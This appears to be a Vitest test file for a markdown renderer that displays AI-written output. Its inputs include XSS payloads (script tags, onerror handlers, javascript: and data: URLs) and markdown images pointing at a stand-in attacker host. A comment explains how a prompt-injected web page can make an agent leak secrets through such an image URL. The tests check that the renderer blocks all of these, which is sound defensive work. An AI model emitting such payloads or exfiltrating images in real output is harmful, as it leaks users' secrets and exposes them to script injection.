import { describe, expect, it } from 'vitest'
import { renderMarkdown } from '../../../utils/markdown/renderMarkdown'

// Assistant and automation output is model-written, so it may carry hostile
// markup (echoed from a web page or file). Rendered markdown must never let it
// through as live HTML.
describe('renderMarkdown', () => {
  it('renders ordinary markdown', () => {
    const html = renderMarkdown('**bold** and `code`\n\n| a | b |\n|---|---|\n| 1 | 2 |\n\n[docs](https://example.com/x)')
    expect(html).toContain('<strong>bold</strong>')
    expect(html).toContain('<code>code</code>')
    expect(html).toContain('<table>')
    expect(html).toContain('href="https://example.com/x"')
  })

  it('wraps each table in a scroll container so wide tables never widen the page', () => {
    const html = renderMarkdown('| a | b |\n|---|---|\n| 1 | 2 |\n\ntext\n\n| c |\n|---|\n| 3 |')
    expect(html.match(/<div class="md-table-scroll"[^>]*><table>/g)).toHaveLength(2)
    expect(html.match(/<\/table><\/div>/g)).toHaveLength(2)
  })

  it('does not let literal table markup in text become a wrapper', () => {
    const html = renderMarkdown('`<table>` and <table><tr><td>x</td></tr></table>')
    expect(html).not.toContain('md-table-scroll')
    expect(html).not.toMatch(/<table>/)
  })

  it.each([
    '<img src=x onerror="alert(1)">',
    '<script>alert(1)</script>',
    'text <iframe src="https://evil"></iframe> more',
    '<div onclick="alert(1)">click</div>',
  ])('shows raw HTML as text: %s', (input) => {
    const html = renderMarkdown(input)
    expect(html).not.toMatch(/<(img|script|iframe|div)\b/i)
    expect(html).toContain('&lt;')
  })

  it.each([
    '[click](javascript:alert(1))',
    '[click](JaVaScRiPt:alert(1))',
    '![x](javascript:alert(1))',
    '[click](data:text/html;base64,PHNjcmlwdD4=)',
    '[click](vbscript:msgbox(1))',
  ])('drops unsafe link and image URLs: %s', (input) => {
    const html = renderMarkdown(input)
    expect(html.toLowerCase()).not.toMatch(/(javascript|vbscript|data):/)
  })

  // A web page the agent reads can ask it to answer with ![](https://attacker/?d=<secret>): an <img> would send the
  // secret the moment the answer is shown. A remote image becomes a link the user can open on purpose.
  it.each([
    ['![chart](https://evil.example/c.png?d=secret)', 'evil.example'],
    ['![](http://evil.example/p)', 'evil.example'],
    ['![x](//evil.example/p)', 'evil.example'],
    ['| a |\n|---|\n| ![t](https://evil.example/t) |', 'evil.example'],
  ])('shows a remote image as a link, never an <img>: %s', (input, host) => {
    const html = renderMarkdown(input)
    expect(html).not.toMatch(/<img\b/i)
    expect(html).toMatch(/<a href="[^"]*evil\.example[^"]*">/)
    expect(html).toContain(host)
  })

  it('names a remote image by its alt text and host, escaped', () => {
    const html = renderMarkdown('![a "quoted" <b>chart</b>](https://img.example/x.png)')
    expect(html).toContain('a &quot;quoted&quot;')
    expect(html).toContain('img.example')
    expect(html).not.toMatch(/<b>/)
  })

  it('still shows an image from this server', () => {
    expect(renderMarkdown('![diagram](./diagram.png)')).toMatch(/<img src="\.\/diagram\.png" alt="diagram">/)
    expect(renderMarkdown('![d](/admin/api/files/d.png)')).toMatch(/<img src="\/admin\/api\/files\/d\.png"/)
  })

  it('keeps safe relative, anchor and mailto links', () => {
    expect(renderMarkdown('[a](./notes.md) [b](#top) [c](mailto:x@y.z)')).toMatch(/href="\.\/notes\.md".*href="#top".*href="mailto:x@y\.z"/)
  })
})
